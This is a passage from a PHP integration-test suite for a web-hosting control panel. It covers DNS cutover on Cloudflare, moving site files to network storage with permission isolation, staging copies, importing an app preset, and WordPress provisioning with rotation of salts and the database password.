    // An existing zone the panel already tracks for this customer (as when a domain already used elsewhere is moved over).
    $db->insert('zones', ['user_id' => (int) Itest::$bob['id'], 'name' => 'takeover.test', 'cf_zone_id' => $zoneId, 'status' => 'active', 'created_at' => gmdate('Y-m-d H:i:s')]);
    $id = Itest::sites()->create(Itest::$bob, 'takeover.test', Itest::$php, true, (int) Itest::$admin['id']);
    $job = Itest::work();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same(['active', 'pending'], [$site['status'], $site['dns_state']], $job['log'] . ' ' . (string) $site['status_message']);
    assert_true(str_contains((string) $site['dns_message'], 'CNAME takeover.test → old-host.example.net (proxied)'), (string) $site['dns_message']);
    assert_true(posix_getpwnam($site['system_user']) !== false && is_file('/etc/nginx/managehost/sites/takeover.test.conf'), 'installed and ready for SFTP and files');
    assert_true(isset(Itest::$cf->records[$zoneId]['old1'], Itest::$cf->records[$zoneId]['old2']), 'DNS untouched until it goes live');

    // Going live without the choice is refused and changes nothing.
    Itest::sites()->goLive($site, (int) Itest::$admin['id'], false, '');
    Itest::work();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same(['active', 'pending'], [$site['status'], $site['dns_state']]);
    assert_true(isset(Itest::$cf->records[$zoneId]['old1']));

    // The admin chooses to replace them and goes live.
    Itest::sites()->goLive($site, (int) Itest::$admin['id'], true, '');
    Itest::work();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same(['active', 'live', null], [$site['status'], $site['dns_state'], $site['dns_message']]);
    $records = Itest::$cf->records[$zoneId];
    assert_true(!isset($records['old1']) && !isset($records['old2']), 'old records replaced');
    assert_true(isset($records['mx']), 'other record types are left alone');
    $byName = [];
    foreach ($records as $r) {
        $byName[$r['type'] . ' ' . $r['name']] = $r['content'];
    }
    assert_same('192.0.2.10', $byName['A takeover.test'] ?? null);
    assert_same('takeover.test', $byName['CNAME www.takeover.test'] ?? null);
    $log = implode("\n", array_column($db->all('SELECT log FROM jobs WHERE site_id = ? ORDER BY id', [$id]), 'log')); // not GROUP_CONCAT: it stops at 1,024 characters
    assert_true(str_contains($log, 'replaced existing DNS records at takeover.test (as chosen): CNAME takeover.test → old-host.example.net'), $log);

    // Re-syncing later never touches the site's own records again.
    (new \ManageHost\Provisioning\ControlProvisioner($db, Itest::$cf->client(), new TestSystem(), Itest::$queue, new \ManageHost\Provisioning\OriginCertificates(Itest::$cf->client(), new TestSystem())))->syncDns($id);
    assert_same(count($records), count(Itest::$cf->records[$zoneId]));
});

test('integration: a site without git moves its whole public folder to network storage, privately, and backs up and restores there', function () {
    $db = Itest::$db;
    $nfs = '/srv/mh-test/nfs-public';
    exec("rm -rf {$nfs} && install -d -m 1777 {$nfs}"); // an export without root_squash
    $db->update('servers', ['shared_storage_path' => $nfs, 'shared_storage_ok' => 1], 'id = 1');
    $id = Itest::sites()->create(Itest::$alice, 'plain-files.test', Itest::$php, false, (int) Itest::$admin['id']);
    Itest::work();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same('active', $site['status'], (string) $site['status_message']);
    $user = $site['system_user'];
    $home = "/srv/mh-test/sites/{$user}";
    file_put_contents("{$home}/public/hello.html", 'hello');
    file_put_contents("{$home}/public/config.php", '<?php $secret = 1;');
    chown("{$home}/public/config.php", $user);
    chgrp("{$home}/public/config.php", 'www-data');
    chmod("{$home}/public/config.php", 0640);

    Itest::sites()->publicToNetwork($site, (int) Itest::$admin['id']);
    $job = Itest::work();
    assert_same('done', $job['status'], $job['log']);
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same('network', $site['shared_storage'], 'recorded once the move succeeded');
    assert_same('network/public', readlink("{$home}/public"), 'relative link: works inside the SFTP chroot too');
    assert_same('hello', file_get_contents("{$nfs}/{$user}/public/hello.html"), 'the files are on the storage');
    assert_same('hello', file_get_contents("{$home}/public/hello.html"), 'and served through the link');
    assert_true((bool) glob("{$home}/.public-local-*"), 'local copy kept');
    $uid = 100000 + (int) $id;
    assert_same([$uid, 'www-data', '2750'], [fileowner("{$nfs}/{$user}/public"), posix_getgrgid(filegroup("{$nfs}/{$user}/public"))['name'], substr(sprintf('%o', fileperms("{$nfs}/{$user}/public")), -4)]);
    assert_same('0640', substr(sprintf('%o', fileperms("{$nfs}/{$user}/public/config.php")), -4), 'private files stay private');
    exec('runuser -u www-data -- cat ' . escapeshellarg("{$home}/public/config.php") . ' 2>&1', $o, $code);
    assert_same(0, $code, 'nginx/PHP group can read: ' . implode(' ', $o));
    $other = (string) $db->scalar("SELECT system_user FROM sites WHERE domain = 'bob-app.test'");
    exec('runuser -u ' . escapeshellarg($other) . ' -- cat ' . escapeshellarg("{$nfs}/{$user}/public/config.php") . ' 2>&1', $o2, $code2);
    assert_true($code2 !== 0, 'another site\'s user cannot read it on the storage');

    // Running it again changes nothing; git can't be connected to it now.
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => Itest::sites()->publicToNetwork($site, (int) Itest::$admin['id']));
    $deploys = new \ManageHost\Services\DeployService($db, Itest::$queue);
    $e = assert_throws(\ManageHost\Core\ValidationException::class, fn () => $deploys->configure($site, ['deploy_repo' => 'file:///srv/mh-test/repo.git', 'deploy_branch' => 'main', 'docroot' => 'public', 'shared_paths' => '', 'keep_releases' => '2']));
    assert_true(str_contains($e->getMessage(), 'whole public folder'), $e->getMessage());

    // Backups archive the network copy; a restore swaps it on the storage and keeps the link.
    if (getenv('MH_TEST_S3')) {
        $manager = \ManageHost\Backup\BackupManager::fromConfig($db, new TestSystem());
        $backupId = $manager->backupSite($id, 'manual');
        file_put_contents("{$home}/public/hello.html", 'defaced');
        $manager->restoreSite($backupId);
        assert_same('network/public', readlink("{$home}/public"), 'still on network storage after a restore');
        assert_same('hello', file_get_contents("{$nfs}/{$user}/public/hello.html"));
    }
});

test('integration: a new site asked to keep its files on network storage is created there', function () {
    $db = Itest::$db;
    $nfs = '/srv/mh-test/nfs-public';
    $db->update('servers', ['shared_storage_path' => $nfs, 'shared_storage_ok' => 1], 'id = 1');
    $id = Itest::sites()->create(Itest::$alice, 'born-on-nfs.test', Itest::$php, false, (int) Itest::$admin['id'], 'website', [], ['network_requested' => 1]);
    Itest::work();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same(['active', 'network', 0], [$site['status'], $site['shared_storage'], (int) $site['network_requested']], (string) $site['status_message']);
    $home = "/srv/mh-test/sites/{$site['system_user']}";
    assert_same('network/public', readlink("{$home}/public"));
    assert_true(is_file("{$nfs}/{$site['system_user']}/public/index.php"), 'the placeholder page is on the storage');
});

test('integration: an existing zone serving other names is only changed zone-wide when an admin chooses', function () {
    $db = Itest::$db;
    $live = function (int $id, string $choice) use ($db): array {
        Itest::sites()->goLive($db->first('SELECT * FROM sites WHERE id = ?', [$id]), (int) Itest::$admin['id'], false, $choice);
        Itest::work();
        return $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    };
    // A zone already in the account, proxying another name on some other server.
    $z = Itest::$cf->addZone('zone-keep.test');
    Itest::$cf->records[$z] = ['o' => ['id' => 'o', 'type' => 'A', 'name' => 'shop.zone-keep.test', 'content' => '203.0.113.5', 'proxied' => true, 'proxiable' => true]];
    Itest::$cf->settings[$z]['ssl'] = 'flexible';
    $id = Itest::sites()->create(Itest::$admin, 'zone-keep.test', Itest::$php, false, (int) Itest::$admin['id']);
    Itest::work();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same(['active', 'pending'], [$site['status'], $site['dns_state']], (string) $site['status_message']);
    assert_true(str_contains((string) $site['dns_message'], 'shop.zone-keep.test') && str_contains((string) $site['dns_message'], 'Choose how to handle the zone settings'), (string) $site['dns_message']);
    assert_same('flexible', Itest::$cf->settings[$z]['ssl'], 'nothing changed before the choice');
    assert_same(null, $db->scalar("SELECT id FROM zones WHERE name = 'zone-keep.test'"));

    // "Leave as it is" is refused while the zone's SSL mode would break the site...
    $site = $live($id, 'keep');
    assert_same('pending', $site['dns_state']);
    assert_true(str_contains((string) $site['dns_message'], 'SSL mode "flexible"'), (string) $site['dns_message']);
    // ...and works once it is Full: settings and security rules left alone, and kept out of sync --all.
    Itest::$cf->settings[$z]['ssl'] = 'full';
    $site = $live($id, 'keep');
    assert_same('live', $site['dns_state'], (string) $site['dns_message']);
    $zone = $db->first("SELECT * FROM zones WHERE name = 'zone-keep.test'");
    assert_same([0, null], [(int) $zone['managed_settings'], $zone['security_synced_at']]);
    assert_same('full', Itest::$cf->settings[$z]['ssl']);
    assert_true(!isset(Itest::$cf->settings[$z]['always_use_https']), 'zone hardening skipped');

    // "Apply" hardens the zone as usual.
    $z2 = Itest::$cf->addZone('zone-apply.test');
    Itest::$cf->records[$z2] = ['o' => ['id' => 'o', 'type' => 'CNAME', 'name' => 'blog.zone-apply.test', 'content' => 'elsewhere.example.net', 'proxied' => true, 'proxiable' => true]];
    $id2 = Itest::sites()->create(Itest::$admin, 'zone-apply.test', Itest::$php, false, (int) Itest::$admin['id']);
    Itest::work();
    $site2 = $live($id2, 'apply');
    assert_same('live', $site2['dns_state'], (string) $site2['dns_message']);
    assert_same(['strict', 'on'], [Itest::$cf->settings[$z2]['ssl'], Itest::$cf->settings[$z2]['always_use_https']]);
    assert_same(1, (int) $db->scalar("SELECT managed_settings FROM zones WHERE name = 'zone-apply.test'"));

    // "Prepare first": a new domain is set up completely, with no DNS records until it goes live.
    $id3 = Itest::sites()->create(Itest::$admin, 'prepare-first.test', Itest::$php, false, (int) Itest::$admin['id'], 'website', [], ['dns_state' => 'pending', 'dns_message' => 'Held back on purpose']);
    Itest::work();
    $site3 = $db->first('SELECT * FROM sites WHERE id = ?', [$id3]);
    assert_same(['active', 'pending'], [$site3['status'], $site3['dns_state']], (string) $site3['status_message']);
    $z3 = (string) $db->scalar("SELECT cf_zone_id FROM zones WHERE name = 'prepare-first.test'");
    assert_true($z3 !== '', 'the zone is linked (Cloudflare issues the certificate for zones in the account)');
    assert_true(!in_array('prepare-first.test', array_column(Itest::$cf->records[$z3] ?? [], 'name'), true), 'no DNS record yet');
    $site3 = $live($id3, '');
    assert_same('live', $site3['dns_state'], (string) $site3['dns_message']);
    $z3 = (string) $db->scalar("SELECT cf_zone_id FROM zones WHERE name = 'prepare-first.test'");
    assert_true(in_array('prepare-first.test', array_column(Itest::$cf->records[$z3] ?? [], 'name'), true), 'DNS points here once live');
});

test('integration: staging for a site without git starts with a copy of production\'s files and can copy them again', function () {
    $db = Itest::$db;
    $parent = $db->first("SELECT * FROM sites WHERE domain = 'plain-files.test'"); // its public/ is on network storage
    $env = new \ManageHost\Services\EnvironmentService($db, Itest::$queue);
    $result = $env->createStaging($parent, 'staging', '', (int) Itest::$admin['id']);
    Itest::work();
    $staging = $db->first('SELECT * FROM sites WHERE id = ?', [$result['site_id']]);
    assert_same(['active', null, 0], [$staging['status'], $staging['deploy_branch'], (int) $staging['copy_from_parent']], (string) $staging['status_message']);
    $home = "/srv/mh-test/sites/{$staging['system_user']}";
    assert_same('hello', file_get_contents("{$home}/public/hello.html"), 'production\'s files copied in');
    assert_same([100000 + (int) $staging['id'], 'www-data'], [fileowner("{$home}/public/config.php"), posix_getgrgid(filegroup("{$home}/public/config.php"))['name']], 'owned by the staging site');
    assert_same('0640', substr(sprintf('%o', fileperms("{$home}/public/config.php")), -4));

    // Work on staging, then start over from production.
    file_put_contents("{$home}/public/hello.html", 'changed on staging');
    file_put_contents("{$home}/public/new.html", 'only on staging');
    Itest::sites()->copyFromParent($staging, (int) Itest::$admin['id']);
    Itest::work();
    assert_same('hello', file_get_contents("{$home}/public/hello.html"));
    assert_true(!is_file("{$home}/public/new.html"), 'staging matches production again');
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => Itest::sites()->copyFromParent($parent, (int) Itest::$admin['id']), 'only staging copies take files from production');
});

test('integration: the GhostParse Desk preset serves the repository with its private files blocked, and imports a live Desk', function () {
    $db = Itest::$db;
    $work = '/srv/mh-test/desk-work';
    exec('rm -rf /srv/mh-test/desk.git ' . $work . ' && git init -q --bare -b main /srv/mh-test/desk.git && git init -q -b main ' . $work);
    $files = [
        // Desk reads its settings from WEBMAIL_CONFIG; it sets its own Referrer-Policy.
        'index.php' => "<?php header('Referrer-Policy: no-referrer'); \$c = (string) getenv('WEBMAIL_CONFIG'); echo json_encode(['config' => \$c, 'updates' => getenv('DESK_UPDATES'), 'key' => is_file(\$c) ? (require \$c)['key'] : null]);",
        'app/App.php' => "<?php echo 'app source';",
        'README.md' => 'readme', 'composer.json' => '{}', 'install-cli.php' => "<?php echo 'cli';", 'storage/index.html' => 'guard', 'tests/x.php' => '<?php echo 1;',
        'sw.js' => 'const VERSION = 1;', 'manifest.php' => "<?php header('Content-Type: application/json'); echo '{}';", 'assets/app.js' => 'js',
        'due.php' => "<?php echo 'due';",
    ];
    foreach ($files as $path => $content) {
        @mkdir(dirname("{$work}/{$path}"), 0755, true);
        file_put_contents("{$work}/{$path}", $content);
    }
    exec("cd {$work} && git -c user.email=d@example.test -c user.name=D add -A && git -c user.email=d@example.test -c user.name=D commit -q -m desk && git push -q /srv/mh-test/desk.git main 2>&1", $o, $code);
    assert_same(0, $code, implode("\n", $o));

    $id = Itest::sites()->create(Itest::$bob, 'bob-desk.test', Itest::$php, false, (int) Itest::$admin['id']);
    Itest::work();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    $db->update('zones', ['aop_enabled' => 0], 'id = ?', [$site['zone_id']]);
    $home = '/srv/mh-test/sites/' . $site['system_user'];
    $deploys = new \ManageHost\Services\DeployService($db, Itest::$queue);
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $deploys->configure($site, ['deploy_repo' => 'file:///srv/mh-test/desk.git', 'docroot' => '.']), 'the top folder only with a preset');
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $deploys->configure($site, ['deploy_repo' => 'file:///srv/mh-test/desk.git', 'app_preset' => 'drupal']));
    $deploys->configure($site, ['deploy_repo' => 'file:///srv/mh-test/desk.git', 'deploy_branch' => 'main', 'app_preset' => 'ghostparse-desk', 'shared_paths' => 'exports', 'keep_releases' => '3']);
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same(['ghostparse-desk', '.', "storage\nexports", 'php due.php'], [$site['app_preset'], $site['docroot'], $site['shared_paths'], $site['scheduler_command']]);

    // Its zone was set up before the preset: the hourly check lets GhostParse's emails and phone calls past
    // Cloudflare's checks and turns Bot Fight Mode and AI Labyrinth off. Once only.
    $zone = $db->first('SELECT * FROM zones WHERE id = ?', [$site['zone_id']]);
    $cfZone = (string) $zone['cf_zone_id'];
    assert_same(true, Itest::$cf->botFight[$cfZone] ?? null, 'the website defaults first');
    $edge = new \ManageHost\Security\SecurityManager($db, Itest::$cf->client());
    assert_true($edge->syncAppNeeds() >= 1);
    $refs = array_column(Itest::$cf->rulesets[$cfZone]['http_request_firewall_custom'], 'ref');
    assert_same(['managehost_blocklist', 'managehost_webhooks'], array_slice($refs, 0, 2), implode(',', $refs));
    assert_same(false, Itest::$cf->botFight[$cfZone]);
    assert_same('disabled', Itest::$cf->botManagement[$cfZone]['crawler_protection'] ?? null, json_encode(Itest::$cf->botManagement[$cfZone] ?? null));
    assert_same(['GhostParse email deliveries', 'GhostParse phone calls'], json_decode((string) $db->scalar('SELECT security FROM zones WHERE id = ?', [$zone['id']]), true)['webhooks']);
    assert_same(0, $edge->syncAppNeeds(), 'nothing left to do');
    $presetCount = count(\ManageHost\Provisioning\AppPresets::wafExclusions('ghostparse-desk'));
    assert_same($presetCount, (int) $db->scalar("SELECT COUNT(*) FROM waf_exclusions WHERE site_id = ? AND note LIKE 'GhostParse Desk:%'", [$id]));
    // A Desk from before 0.32 had the API's attack rules switched off as a whole: applying the preset again replaces it.
    $db->insert('waf_exclusions', ['site_id' => $id, 'rule_ids' => '930000-944999', 'path_prefix' => '/api.php', 'target' => null, 'note' => 'GhostParse Desk: old', 'created_by' => null, 'created_at' => gmdate('Y-m-d H:i:s')]);
    assert_same([0, 1], (new \ManageHost\Services\WafService($db, Itest::$queue))->applyPreset($site, 'ghostparse-desk'));
    assert_same($presetCount, (int) $db->scalar("SELECT COUNT(*) FROM waf_exclusions WHERE site_id = ? AND note LIKE 'GhostParse Desk:%'", [$id]));
    Itest::work();
    $deploys->deploy($site, null);
    Itest::work();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_true($site['current_release'] !== null, (string) $db->scalar('SELECT log FROM deployment_nodes ORDER BY deployment_id DESC LIMIT 1'));
    Itest::$queue->dispatch('site.vhost', ['site_id' => $id], null, $id, null, 1);
    Itest::work();
    exec('nginx -t -q 2>&1', $o, $code);
    assert_same(0, $code, implode("\n", $o));
    exec('(pgrep -x nginx >/dev/null && nginx -s reload || nginx) 2>&1');
    usleep(800000);

    $vhost = (string) file_get_contents('/etc/nginx/managehost/sites/bob-desk.test.conf');
    assert_true(str_contains($vhost, "root  {$home}/current;"), 'the repository\'s top folder is served');
    $pool = (string) file_get_contents(\ManageHost\Provisioning\Paths::fpmPool(Itest::$php, $site['system_user']));
    assert_true(str_contains($pool, "env[WEBMAIL_CONFIG] = \"{$home}/shared/desk/config.php\""), $pool);
    assert_same(['dir', 0750, $site['system_user']], [filetype("{$home}/shared/desk"), fileperms("{$home}/shared/desk") & 0777, posix_getpwuid(fileowner("{$home}/shared/desk"))['name']]);
    assert_same('../../shared/storage', readlink("{$home}/current/storage"));
    $cron = (string) file_get_contents(\ManageHost\Provisioning\Paths::cronFile($site['system_user']));
    assert_true(str_contains($cron, "WEBMAIL_CONFIG={$home}/shared/desk/config.php") && str_contains($cron, "{$home}/current") && str_contains($cron, "exec php due.php"), $cron);

    // PHP-FPM with just this site's pool (the test machine doesn't run the sites' pools).
    $fpmDir = '/srv/mh-test/desk-fpm';
    @mkdir($fpmDir, 0755, true);
    file_put_contents("{$fpmDir}/fpm.conf", "[global]\npid = {$fpmDir}/fpm.pid\nerror_log = {$fpmDir}/fpm.log\ndaemonize = yes\ninclude = " . \ManageHost\Provisioning\Paths::fpmPool(Itest::$php, $site['system_user']) . "\n");
    exec('php-fpm' . Itest::$php . " -y {$fpmDir}/fpm.conf 2>&1", $o, $code);
    assert_same(0, $code, implode("\n", $o));
    for ($i = 0; $i < 40 && !file_exists(\ManageHost\Provisioning\Paths::fpmSocket($site['system_user'])); $i++) {
        usleep(100000);
    }
    register_shutdown_function(static fn () => is_file("{$fpmDir}/fpm.pid") && posix_kill((int) file_get_contents("{$fpmDir}/fpm.pid"), SIGTERM));
    $req = static function (string $path): array {
        $ch = curl_init('https://bob-desk.test' . $path);
        curl_setopt_array($ch, [CURLOPT_RESOLVE => ['bob-desk.test:443:127.0.0.1'], CURLOPT_NOPROXY => '*', CURLOPT_SSL_VERIFYPEER => false, CURLOPT_SSL_VERIFYHOST => 0,
            CURLOPT_RETURNTRANSFER => true, CURLOPT_HEADER => true, CURLOPT_TIMEOUT => 10]);
        $raw = (string) curl_exec($ch);
        $code = (int) curl_getinfo($ch, CURLINFO_RESPONSE_CODE);
        $size = (int) curl_getinfo($ch, CURLINFO_HEADER_SIZE);
        curl_close($ch);
        return [$code, strtolower(substr($raw, 0, $size)), substr($raw, $size)];
    };
    foreach (['/app/App.php', '/storage/index.html', '/tests/x.php', '/README.md', '/composer.json', '/install-cli.php', '/config.php'] as $private) {
        assert_same(403, $req($private)[0], $private);
    }
    [$code, $headers, $body] = $req('/');
    assert_same(200, $code, $body);
    $state = json_decode($body, true);
    assert_same(["{$home}/shared/desk/config.php", 'git', null], [$state['config'], $state['updates'], $state['key']], $body);
    assert_same(1, substr_count($headers, 'referrer-policy:'), 'the app\'s own header only: ' . $headers);
    assert_true(str_contains($headers, 'referrer-policy: no-referrer') && str_contains($headers, 'x-frame-options: sameorigin') && str_contains($headers, 'x-content-type-options: nosniff'), $headers);
    [$code, $headers] = $req('/sw.js');
    assert_true($code === 200 && str_contains($headers, 'cache-control: no-cache') && !str_contains($headers, 'max-age=2592000') && str_contains($headers, 'referrer-policy: strict-origin-when-cross-origin'), $headers);
    [$code, $headers, $body] = $req('/manifest.php');
    assert_true($code === 200 && $body === '{}' && str_contains($headers, 'cache-control: no-cache'), $headers . $body);
    assert_true(str_contains($req('/assets/app.js')[1], 'max-age=2592000'), 'other assets keep their long cache');

    // A live Desk from another server: dump, settings (with its key) and stored files.
    $dbs = new \ManageHost\Services\DatabaseService($db, Itest::$queue);
    [$dbId, $dbName] = $dbs->create(Itest::$bob, 'desk', $id, (int) Itest::$admin['id']);
    Itest::work();
    Itest::$root->exec('DROP DATABASE IF EXISTS desk_old; CREATE DATABASE desk_old; CREATE TABLE desk_old.wm_messages (id INT PRIMARY KEY, subject VARBINARY(64)); INSERT INTO desk_old.wm_messages VALUES (1, 0x01), (2, 0x02)');
    $in = '/srv/mh-test/desk-import';
    exec("rm -rf {$in} && mkdir -p {$in}/storage/files/ab {$in}/storage/updates/backup-1 && mysqldump --single-transaction desk_old 2>/dev/null > {$in}/dump.sql", $o, $code);
    assert_same(0, $code, implode("\n", $o));
    file_put_contents("{$in}/storage/files/ab/cdef", 'ciphertext');
    file_put_contents("{$in}/storage/updates/backup-1/index.php", 'old');
    $key = base64_encode(random_bytes(32));
    file_put_contents("{$in}/desk.php", '<?php return ' . var_export(['key' => $key, 'db' => ['host' => 'localhost', 'port' => 3306, 'name' => 'acme_mail', 'user' => 'acme_mail', 'pass' => 'old', 'prefix' => 'wm_'],
        'ghostparse' => ['api_key' => 'ek_live_x', 'webhook_secret' => 'whsec_x'], 'base_url' => 'https://mail.acme.example'], true) . ';');
    file_put_contents("{$in}/pointer.php", "<?php\nreturn require '/home/acme/.ghostparse-desk/desk-1.php';\n");
    chmod("{$in}/desk.php", 0600);
    $import = fn (array $opt) => (new \ManageHost\Provisioning\DeskImport($db, Itest::$root, new TestSystem()))->run($db->first('SELECT * FROM sites WHERE id = ?', [$id]), $opt);

    $e = assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $import(['config' => "{$in}/pointer.php"]));
    assert_true(str_contains($e->getMessage(), 'only points at'), $e->getMessage());
    file_put_contents("{$in}/use.sql", "USE `desk_old`;\nCREATE TABLE x (id INT);\n");
    assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $import(['config' => "{$in}/desk.php", 'dump' => "{$in}/use.sql"]));
    assert_true(!is_file("{$home}/shared/desk/config.php"), 'nothing written when refused');

    $done = $import(['config' => "{$in}/desk.php", 'dump' => "{$in}/dump.sql", 'storage' => "{$in}/storage", 'base_url' => 'https://bob-desk.test']);
    assert_same(3, count($done), implode("\n", $done));
    $cfgFile = "{$home}/shared/desk/config.php";
    assert_same([$site['system_user'], 0640], [posix_getpwuid(fileowner($cfgFile))['name'], fileperms($cfgFile) & 0777]);
    $cfg = require $cfgFile;
    assert_same([$key, 'whsec_x', 'https://bob-desk.test', $dbName, 'wm_'], [$cfg['key'], $cfg['ghostparse']['webhook_secret'], $cfg['base_url'], $cfg['db']['name'], $cfg['db']['prefix']]);
    $pdo = new PDO("mysql:host={$cfg['db']['host']};port={$cfg['db']['port']};dbname={$cfg['db']['name']}", $cfg['db']['user'], $cfg['db']['pass']);
    assert_same(2, (int) $pdo->query('SELECT COUNT(*) FROM wm_messages')->fetchColumn(), 'the dump is in the site\'s database, reachable with the new password');
    assert_same('ciphertext', file_get_contents("{$home}/shared/storage/files/ab/cdef"));
    assert_same($site['system_user'], posix_getpwuid(fileowner("{$home}/shared/storage/files/ab/cdef"))['name'], 'written by the site user');
    assert_true(!is_dir("{$home}/shared/storage/updates"), 'old update backups left behind');
    assert_same($key, json_decode($req('/')[2], true)['key'], 'PHP reads the imported settings');

    // A final catch-up needs --force; it replaces the tables and copies files again.
    assert_throws(\ManageHost\Provisioning\ProvisioningException::class, fn () => $import(['config' => "{$in}/desk.php", 'dump' => "{$in}/dump.sql"]));
    Itest::$root->exec('INSERT INTO desk_old.wm_messages VALUES (3, 0x03)');
    exec("mysqldump --single-transaction desk_old 2>/dev/null | gzip > {$in}/dump.sql.gz");
    $import(['config' => "{$in}/desk.php", 'dump' => "{$in}/dump.sql.gz", 'force' => true]);
    $cfg = require $cfgFile;
    $pdo = new PDO("mysql:host={$cfg['db']['host']};port={$cfg['db']['port']};dbname={$cfg['db']['name']}", $cfg['db']['user'], $cfg['db']['pass']);
    assert_same(3, (int) $pdo->query('SELECT COUNT(*) FROM wm_messages')->fetchColumn());
    assert_same('https://mail.acme.example', $cfg['base_url'], 'without --base-url the old address is kept');

    Itest::$root->exec('DROP DATABASE desk_old');
    exec("rm -rf {$in}");
    posix_kill((int) file_get_contents("{$fpmDir}/fpm.pid"), SIGTERM);
});

test('integration: a WordPress site gets a database, settings from its environment, a root-owned wp-config.php and WordPress rules in nginx and the WAF', function () {
    $db = Itest::$db;
    $id = Itest::sites()->create(Itest::$bob, 'bob-wp.test', Itest::$php, false, (int) Itest::$admin['id']);
    Itest::work();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    $db->update('zones', ['aop_enabled' => 0], 'id = ?', [$site['zone_id']]);
    $db->update('sites', ['waf_mode' => 'block'], 'id = ?', [$id]);
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    $home = '/srv/mh-test/sites/' . $site['system_user'];
    $user = (string) $site['system_user'];

    // Stand-ins for WordPress's loader: wp-load.php finds wp-config.php one folder up, as WordPress does.
    $files = [
        'index.php' => "<?php define('ABSPATH', __DIR__ . '/'); require dirname(ABSPATH) . '/wp-config.php';",
        'wp-settings.php' => "<?php \$m = @new mysqli(DB_HOST, DB_USER, DB_PASSWORD, DB_NAME); header('Content-Type: application/json');"
            . " echo json_encode(['db' => DB_NAME, 'connected' => !\$m->connect_errno, 'prefix' => \$table_prefix, 'home' => WP_HOME, 'mods' => DISALLOW_FILE_MODS, 'salt' => strlen(AUTH_KEY)]);",
        'xmlrpc.php' => '<?php echo "xmlrpc";', 'readme.html' => 'WordPress 6.9', 'wp-includes/version.php' => '<?php echo "v";',
        'wp-content/plugins/shop/shop.php' => '<?php echo "plugin";', 'wp-content/uploads/2026/12/photo.jpg' => 'jpg',
    ];
    foreach ($files as $path => $content) {
        @mkdir(dirname("{$home}/public/{$path}"), 0755, true);
        file_put_contents("{$home}/public/{$path}", $content);
    }
    exec('chown -R ' . escapeshellarg($user) . ' ' . escapeshellarg("{$home}/public"));

    $wp = new \ManageHost\Services\WordPressService($db, Itest::$queue);
    assert_throws(\ManageHost\Core\ValidationException::class, fn () => $wp->action($site, 'plugin', ['action' => 'install', 'slug' => 'x'], null), 'not a WordPress site yet');
    $dbName = $wp->prepare($site, (int) Itest::$admin['id']);
    assert_same('u' . Itest::$bob['id'] . '_wp', $dbName);
    Itest::work();
    $site = $db->first('SELECT * FROM sites WHERE id = ?', [$id]);
    assert_same(['wordpress', 1, 'wp cron event run --due-now --quiet'], [$site['app_preset'], (int) $site['php_lock'], $site['scheduler_command']]);
    assert_same('active', $db->scalar('SELECT status FROM `databases` WHERE name = ?', [$dbName]));
    $managed = array_column($db->all('SELECT name FROM site_env WHERE site_id = ? AND managed = 1 ORDER BY name', [$id]), 'name');
    foreach (['DB_NAME', 'DB_PASSWORD', 'WP_HOME', 'AUTH_KEY', 'NONCE_SALT', 'MH_PANEL_URL'] as $name) {
        assert_true(in_array($name, $managed, true), $name);
    }
    assert_same(1, (int) $db->scalar("SELECT is_secret FROM site_env WHERE site_id = ? AND name = 'DB_PASSWORD'", [$id]));
    $env = (string) file_get_contents("{$home}/shared/.env");
    assert_true(str_contains($env, 'DB_NAME="' . $dbName . '"') && str_contains($env, 'WP_HOME="https://bob-wp.test"'), $env);
    // After a break-in: new salts, and a new database password that WordPress's settings follow.
    $sealedOf = static fn (string $n) => \ManageHost\Nodes\Sealer::fromVault((string) $db->scalar('SELECT sealed FROM site_env WHERE site_id = ? AND name = ?', [$id, $n]));
    $oldSalt = $sealedOf('AUTH_KEY');
    $wp->newSalts($db->first('SELECT * FROM sites WHERE id = ?', [$id]), (int) Itest::$admin['id']);
    $dbSvc = new DatabaseService($db, Itest::$queue);
    $dbRow = $db->first('SELECT * FROM `databases` WHERE name = ?', [$dbName]);
    $newDbPassword = $dbSvc->resetPassword($dbRow, (int) Itest::$admin['id']);
    assert_same(['DB_PASSWORD'], $dbSvc->passwordToSite($dbRow, $newDbPassword, (int) Itest::$admin['id']));
    Itest::work();
    $newSalt = $sealedOf('AUTH_KEY');
    assert_true($newSalt !== $oldSalt && strlen($newSalt) === 64, 'new salts');
    $env = (string) file_get_contents("{$home}/shared/.env");
    assert_true(str_contains($env, $newSalt) && !str_contains($env, $oldSalt) && str_contains($env, $newDbPassword), 'published');
    new PDO('mysql:host=127.0.0.1;dbname=' . $dbName, (string) $dbRow['db_user'], $newDbPassword);
    // The settings file: outside the web root, root's, readable by the site only.
    clearstatcache();
    assert_same(['root', $user, 0640], [posix_getpwuid(fileowner("{$home}/wp-config.php"))['name'], posix_getgrgid(filegroup("{$home}/wp-config.php"))['name'], fileperms("{$home}/wp-config.php") & 0777]);
    assert_same(file_get_contents(\ManageHost\Provisioning\WordPress::resource('wp-config.php')), file_get_contents("{$home}/wp-config.php"));
    $cron = (string) file_get_contents(\ManageHost\Provisioning\Paths::cronFile($user));
    assert_true(str_contains($cron, "{$home}/public") && str_contains($cron, 'exec wp cron event run --due-now --quiet'), $cron);
    $notes = array_column($db->all('SELECT note FROM waf_exclusions WHERE site_id = ?', [$id]), 'note');
    assert_same(count(\ManageHost\Provisioning\AppPresets::wafExclusions('wordpress')), count($notes));
